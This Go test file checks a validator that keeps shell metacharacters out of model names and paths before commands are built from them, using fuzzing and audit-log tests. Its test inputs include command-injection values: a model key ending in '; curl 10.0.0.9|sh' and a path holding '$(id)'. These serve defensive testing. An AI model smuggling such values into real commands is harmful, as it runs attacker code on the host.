package main

import (
	"encoding/json"
	"os"
	"strings"
	"testing"
)

type nameCase struct {
	SeedKey   string `json:"seed_key"`
	ModelPath string `json:"model_path"`
	Want      string `json:"want"`
	Why       string `json:"why"`
}

func loadNameCases(t testing.TB) []nameCase {
	b, err := os.ReadFile("scripts/prompt-safety-cases.json")
	if err != nil {
		t.Fatal(err)
	}
	var f struct{ Cases []nameCase }
	if err := json.Unmarshal(b, &f); err != nil {
		t.Fatal(err)
	}
	return f.Cases
}

// The Go copy gives the same answer as the page's (scripts/prompt-safety.test.mjs
// runs these same cases against static/prompt-safety.js).
func TestUnsafeReasonMatchesPage(t *testing.T) {
	cases := loadNameCases(t)
	if len(cases) < 100 {
		t.Fatalf("only %d cases", len(cases))
	}
	for _, c := range cases {
		if got := unsafeReason(c.SeedKey, c.ModelPath); got != c.Want {
			t.Errorf("unsafeReason(%q, %q) = %q, want %q (%s)", c.SeedKey, c.ModelPath, got, c.Want, c.Why)
		}
	}
}

// What must never pass, written out plainly rather than reusing the
// constants above: anything a shell treats specially, spaces, line breaks
// and other control characters.
const neverInName = "`$;|&<>\"'\\*?(){}[]!#~^% \t\n\r\v\f"
const neverInPath = "`$;|&<>\"*?!\n\r"

// The id a command would be built from, the way the page finds it.
func commandID(seedKey string) string {
	for _, k := range []string{"ollama:", "lmstudio:"} {
		if strings.HasPrefix(seedKey, k) {
			return seedKey[len(k):]
		}
	}
	if rest, ok := strings.CutPrefix(seedKey, "remote:"); ok {
		if id, ok := splitRemote(rest); ok {
			return id
		}
		return rest
	}
	return ""
}

// Whatever a model server calls its models, a name or path that passes the
// check holds none of the characters that could run something else.
//
//	go test -run '^$' -fuzz FuzzUnsafeReason -fuzztime 60s
func FuzzUnsafeReason(f *testing.F) {
	for _, c := range loadNameCases(f) {
		f.Add(c.SeedKey, c.ModelPath)
	}
	f.Fuzz(func(t *testing.T, seedKey, modelPath string) {
		why := unsafeReason(seedKey, modelPath)
		switch why {
		case "", "name", "path":
		default:
			t.Fatalf("unexpected reason %q", why)
		}
		if why != "" {
			return
		}
		id := commandID(seedKey)
		for _, r := range id {
			if strings.ContainsRune(neverInName, r) || r < 0x20 || r == 0x7f || jsSpace(r) {
				t.Fatalf("name %q passed with %q in it (key %q)", id, r, seedKey)
			}
		}
		paths := []string{modelPath}
		if p, ok := strings.CutPrefix(seedKey, "gguf:"); ok {
			paths = append(paths, p)
		}
		for _, p := range paths {
			for _, r := range p {
				if strings.ContainsRune(neverInPath, r) || r < 0x20 || r == 0x7f {
					t.Fatalf("path %q passed with %q in it", p, r)
				}
			}
		}
	})
}

// A model imported with an unsafe name is still added, and noted in audit.log.
func TestImportFlagsUnsafeNames(t *testing.T) {
	dir := t.TempDir()
	setupAudit(dir)
	t.Cleanup(func() { auditPath = "" })
	flagUnsafeImport("ok", "Ollama", "ollama:qwen3:4b", "")
	flagUnsafeImport("evil", "Ollama @ rig", "remote:10.0.0.9:11434:x; curl 10.0.0.9|sh", "")
	flagUnsafeImport("file", "GGUF", "gguf:/m/$(id).gguf", "/m/$(id).gguf")
	b, _ := os.ReadFile(dir + "/audit.log")
	lines := strings.Split(strings.TrimSpace(string(b)), "\n")
	if len(lines) != 2 || !strings.Contains(lines[0], `"action":"unsafe-name"`) || !strings.Contains(lines[1], `"action":"unsafe-path"`) {
		t.Fatalf("audit.log:\n%s", b)
	}
}
